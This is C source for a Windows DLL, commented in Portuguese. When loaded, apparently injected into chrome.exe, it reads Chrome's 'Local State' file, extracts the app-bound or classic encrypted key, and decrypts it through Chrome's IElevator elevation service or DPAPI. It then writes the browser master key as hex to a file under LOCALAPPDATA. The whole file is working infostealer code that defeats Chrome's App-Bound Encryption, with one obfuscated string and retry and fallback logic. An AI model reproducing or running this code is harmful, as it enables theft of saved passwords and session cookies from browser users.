#include <windows.h>
#include <objbase.h>
#include <wincrypt.h>
#include <stdio.h>

static const CLSID CLSID_Elevator =
    {0x708860E0, 0xF641, 0x4611, {0x88, 0x95, 0x7D, 0x86, 0x7D, 0xD3, 0x67, 0x5B}};
static const IID IID_Elevator =
    {0x1BF5208B, 0x295F, 0x4992, {0xB5, 0xF4, 0x3A, 0x9B, 0xB6, 0x49, 0x48, 0x38}};

typedef HRESULT(STDMETHODCALLTYPE* DecryptDataFn)(void*, BSTR, BSTR*);
static DWORD g_os_crypt = 0;
static BYTE g_amostra[48] = {0};
static DWORD g_amostra_n = 0;
static DWORD g_ultimo_pos = 0;
static DWORD g_codigo = 0;
static DWORD g_ultimo_achou = 0;
static DWORD g_enc = 0;
static DWORD g_gle = 0;

static void hex_arquivo(const wchar_t* caminho, const BYTE* dados, DWORD n) {
    HANDLE f = CreateFileW(caminho, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (f == INVALID_HANDLE_VALUE) return;
    static const char* hx = "0123456789abcdef";
    char par[3] = {0, 0, 0}; DWORD w = 0;
    for (DWORD i = 0; i < n; ++i) { par[0] = hx[dados[i] >> 4]; par[1] = hx[dados[i] & 0x0f]; WriteFile(f, par, 2, &w, NULL); }
    CloseHandle(f);
}
static void erro_arquivo(const wchar_t* caminho, const char* texto, unsigned long extra) {
    HANDLE f = CreateFileW(caminho, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (f == INVALID_HANDLE_VALUE) return;
    char b[160] = {0}; wsprintfA(b, "%s:0x%08lx", texto, extra);
    DWORD w = 0; WriteFile(f, b, (DWORD)lstrlenA(b), &w, NULL); CloseHandle(f);
}
static BYTE* ler_tudo(const wchar_t* caminho, DWORD* n) {
    HANDLE f = CreateFileW(caminho, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (f == INVALID_HANDLE_VALUE) return NULL;
    LARGE_INTEGER t; if (!GetFileSizeEx(f, &t) || t.QuadPart <= 0 || t.QuadPart > 8u * 1024u * 1024u) { CloseHandle(f); return NULL; }
    BYTE* d = (BYTE*)HeapAlloc(GetProcessHeap(), 0, (SIZE_T)t.QuadPart);
    if (!d) { CloseHandle(f); return NULL; }
    DWORD l = 0;
    if (!ReadFile(f, d, (DWORD)t.QuadPart, &l, NULL) || l == 0) { HeapFree(GetProcessHeap(), 0, d); CloseHandle(f); return NULL; }
    CloseHandle(f); *n = l; return d;
}
static BOOL extrair_blob(const BYTE* json, DWORD n, const char* ag, BYTE** out, DWORD* out_n) {
    DWORD ag_n = (DWORD)lstrlenA(ag), pos = 0; BOOL achou = FALSE;
    // diagnostico: o buffer contem mesmo a secao os_crypt?
    g_os_crypt = 0; g_enc = 0; g_amostra_n = 0;
    for (DWORD i = 0; i + 13 < n; ++i) {
        if (memcmp(json + i, "os_crypt", 8) == 0) ++g_os_crypt;
        if (memcmp(json + i, "encrypted_key", 13) == 0) {
            ++g_enc;
            if (g_amostra_n == 0) {
                DWORD copia = (n - i) > 48 ? 48 : (n - i);
                CopyMemory(g_amostra, json + i, copia);
                g_amostra_n = copia;
            }
        }
    }
    for (DWORD i = 0; i + ag_n < n; ++i) {
        DWORD k = 0; for (k = 0; k < ag_n; ++k) if (json[i + k] != (BYTE)ag[k]) break;
        if (k == ag_n) { pos = i + ag_n; achou = TRUE; g_ultimo_pos = pos; g_ultimo_achou = 1; break; }
    }
    if (!achou) return FALSE;
    // A agulha ja inclui o inicio do valor ("encrypted_key":"), entao pos aponta
    // direto para o primeiro caractere do base64.
    DWORD fim = pos;
    while (fim < n && json[fim] != '"') ++fim;
    g_codigo = (fim >= n) ? 11 : 1;
    if (fim >= n) return FALSE;
    if (fim <= pos) return FALSE;
    BYTE* bin = (BYTE*)HeapAlloc(GetProcessHeap(), 0, (fim - pos) * 3 / 4 + 8);
    if (!bin) return FALSE;
    // Base64 proprio: dentro do chrome.exe o CryptStringToBinaryA falhou (cod 13)
    // e fora funcionou com o mesmo arquivo. Sem dependencia de crypt32.
    DWORD t = 0;
    {
        static const signed char mapa[256] = {
            -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
            -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
            -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,62,-1,-1,-1,63,
            52,53,54,55,56,57,58,59,60,61,-1,-1,-1,-2,-1,-1,
            -1,0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,
            15,16,17,18,19,20,21,22,23,24,25,-1,-1,-1,-1,-1,
            -1,26,27,28,29,30,31,32,33,34,35,36,37,38,39,40,
            41,42,43,44,45,46,47,48,49,50,51,-1,-1,-1,-1,-1,
            -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
            -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
            -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
            -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
            -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
            -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
            -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
            -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        };
        DWORD acumulado = 0, bits = 0;
        for (DWORD k = 0; k < fim - pos; ++k) {
            const signed char v = mapa[json[pos + k]];
            if (v == -1) continue;      // ignora \r \n espaco
            if (v == -2) break;         // '=' terminou
            acumulado = (acumulado << 6) | (DWORD)v;
            bits += 6;
            if (bits >= 8) {
                bits -= 8;
                if (t < (fim - pos)) bin[t++] = (BYTE)((acumulado >> bits) & 0xFF);
            }
        }
    }
    if (t <= 4) {
        g_codigo = 14; HeapFree(GetProcessHeap(), 0, bin); return FALSE;
    }
    *out = bin; *out_n = t; return TRUE;
}
static BOOL pela_elevacao(const BYTE* blob, DWORD blob_n, BYTE* chave, DWORD* chave_n, unsigned long* err) {
    const HRESULT ini = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    void* obj = NULL;
    const HRESULT hr = CoCreateInstance(&CLSID_Elevator, NULL, CLSCTX_LOCAL_SERVER, &IID_Elevator, &obj);
    if (FAILED(hr) || !obj) { if (SUCCEEDED(ini)) CoUninitialize(); *err = (unsigned long)hr; return FALSE; }
    void** vt = *(void***)obj;
    BSTR entrada = SysAllocStringByteLen((const char*)(blob + 4), blob_n - 4);
    BSTR saida = NULL;
    DWORD ultimo_erro = 0;
    // IElevator (Chromium elevation_service_idl.idl):
    //   vt[3] RunRecoveryCRXElevated(6 args)
    //   vt[4] EncryptData(ProtectionLevel, BSTR, BSTR*, DWORD*)
    //   vt[5] DecryptData(BSTR ciphertext, BSTR* plaintext, DWORD* last_error)
    // O blob recebido ja teve o prefixo APPB removido; o servico espera o
    // blob DPAPI puro (SYSTEM primeiro, usuario depois).
    typedef HRESULT(STDMETHODCALLTYPE* FDEC)(void*, BSTR, BSTR*, DWORD*);
    const HRESULT r = ((FDEC)vt[5])(obj, entrada, &saida, &ultimo_erro);
    *err = (unsigned long)r;
    g_gle = ultimo_erro;
    BOOL ok = FALSE;
    if (r == S_OK && saida) {
        const UINT n = SysStringByteLen(saida);
        if (n > 0 && n <= 64) { CopyMemory(chave, saida, n); *chave_n = n; ok = TRUE; }
    }
    if (saida) SysFreeString(saida);
    SysFreeString(entrada);
    ((IUnknown*)obj)->lpVtbl->Release((IUnknown*)obj);
    if (SUCCEEDED(ini)) CoUninitialize();
    return ok;
}
static BOOL pelo_dpapi(const BYTE* blob, DWORD blob_n, BYTE* chave, DWORD* chave_n, unsigned long* err) {
    DATA_BLOB e = {0}; e.cbData = blob_n - 4; e.pbData = (BYTE*)blob + 4;
    DATA_BLOB p = {0};
    if (CryptUnprotectData(&e, NULL, NULL, NULL, NULL, CRYPTPROTECT_UI_FORBIDDEN, &p) && p.cbData > 0 && p.cbData <= 64) {
        CopyMemory(chave, p.pbData, p.cbData); *chave_n = p.cbData; LocalFree(p.pbData); return TRUE;
    }
    *err = GetLastError(); return FALSE;
}
static DWORD WINAPI trabalho(LPVOID p) {
    (void)p; Sleep(1500);
    wchar_t base[MAX_PATH] = {0};
    if (GetEnvironmentVariableW(L"LOCALAPPDATA", base, MAX_PATH) == 0) return 1;
    wchar_t estado[MAX_PATH * 2], saida[MAX_PATH * 2], erro[MAX_PATH * 2];
    wsprintfW(estado, XOBFW(L"%s\\Google\\Chrome\\User Data\\Local State"), base);
    wsprintfW(saida, L"%s\\2p_abe.bin", base);
    wsprintfW(erro, L"%s\\2p_abe.err", base);
    DWORD n = 0;
    BYTE* json = NULL;
    BYTE* blob = NULL;
    DWORD blob_n = 0;
    BOOL tem = FALSE;
    BYTE primeiros[16] = {0};
    // O Chrome reescreve o Local State ao subir: uma leitura unica pode pegar o
    // arquivo em transicao (sem o campo). Tenta algumas vezes.
    for (int tentativa = 0; tentativa < 15 && !tem; ++tentativa) {
        json = ler_tudo(estado, &n);
        if (!json) { Sleep(400); continue; }
        if (n >= 16) CopyMemory(primeiros, json, 16);
        tem = extrair_blob(json, n, XOBF("\"app_bound_encrypted_key\":\""), &blob, &blob_n);
        if (!tem) {
            // o arquivo alterna: em algumas versoes o blob APPB vem no campo
            // "encrypted_key" (medido nas rodadas 169-171)
            tem = extrair_blob(json, n, "\"encrypted_key\":\"", &blob, &blob_n);
        }
        HeapFree(GetProcessHeap(), 0, json);
        if (!tem) Sleep(400);
    }
    if (!tem) {
        // Fallback: a chave classica (v10) existe no mesmo arquivo e o DPAPI do
        // usuario abre. Antes o codigo dava return aqui e nunca tentava.
        for (int tentativa = 0; tentativa < 10 && !tem; ++tentativa) {
            json = ler_tudo(estado, &n);
            if (!json) { Sleep(400); continue; }
            tem = extrair_blob(json, n, "\"encrypted_key\":\"", &blob, &blob_n);
            HeapFree(GetProcessHeap(), 0, json);
            if (!tem) Sleep(400);
        }
        if (tem) {
            BYTE chave[64] = {0};
            DWORD chave_n = 0;
            unsigned long falha_dp = 0;
            if (pelo_dpapi(blob, blob_n, chave, &chave_n, &falha_dp)) {
                hex_arquivo(saida, chave, chave_n);
                HeapFree(GetProcessHeap(), 0, blob);
                return 0;
            }
            HeapFree(GetProcessHeap(), 0, blob);
            erro_arquivo(erro, "classica_dpapi", falha_dp);
            return 5;
        }
        wchar_t dbg[MAX_PATH * 2];
        wsprintfW(dbg, L"%s\\2p_abe.dbg", base);
        {
            HANDLE df = CreateFileW(dbg, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                                    FILE_ATTRIBUTE_NORMAL, NULL);
            if (df != INVALID_HANDLE_VALUE) {
                char linha[256];
                wsprintfA(linha, "n=%lu os=%lu enc=%lu achou=%lu pos=%lu tem=%d cod=%lu blobn=%lu amostra=",
                          n, g_os_crypt, g_enc, g_ultimo_achou, g_ultimo_pos, (int)tem, g_codigo, blob_n);
                DWORD p = (DWORD)lstrlenA(linha);
                for (DWORD q = 0; q < g_amostra_n && p + 2 < 250; ++q) {
                    static const char* hx2 = "0123456789abcdef";
                    linha[p++] = hx2[g_amostra[q] >> 4]; linha[p++] = hx2[g_amostra[q] & 0x0f];
                }
                linha[p] = 0;
                DWORD wr = 0;
                WriteFile(df, linha, (DWORD)lstrlenA(linha), &wr, NULL);
                CloseHandle(df);
            }
        }
        erro_arquivo(erro, "sem_key", n);
        return 3;
    }
    BYTE chave[64] = {0}; DWORD chave_n = 0; unsigned long falha = 0, falha2 = 0;
    BOOL ok = pela_elevacao(blob, blob_n, chave, &chave_n, &falha);
    if (!ok) ok = pelo_dpapi(blob, blob_n, chave, &chave_n, &falha2);
    HeapFree(GetProcessHeap(), 0, blob);
    if (!ok) { wchar_t msg[96]; wsprintfW(msg, L"elevador=0x%08lx gle=0x%08lx dpapi=0x%08lx", falha, g_gle, falha2); erro_arquivo(erro, "elevador_falhou", 0); { HANDLE ef = CreateFileW(erro, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL); if (ef != INVALID_HANDLE_VALUE) { char linha[128]; int n2 = WideCharToMultiByte(CP_ACP, 0, msg, -1, linha, sizeof(linha), NULL, NULL); DWORD wr = 0; if (n2 > 1) WriteFile(ef, linha, (DWORD)(n2 - 1), &wr, NULL); CloseHandle(ef); } } return 4; }
    hex_arquivo(saida, chave, chave_n);
    return 0;
}
BOOL WINAPI DllMain(HINSTANCE i, DWORD m, LPVOID r) {
    (void)r;
    if (m == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(i);
        HANDLE t = CreateThread(NULL, 0, trabalho, NULL, 0, NULL);
        if (t) CloseHandle(t);
    }
    return TRUE;
}


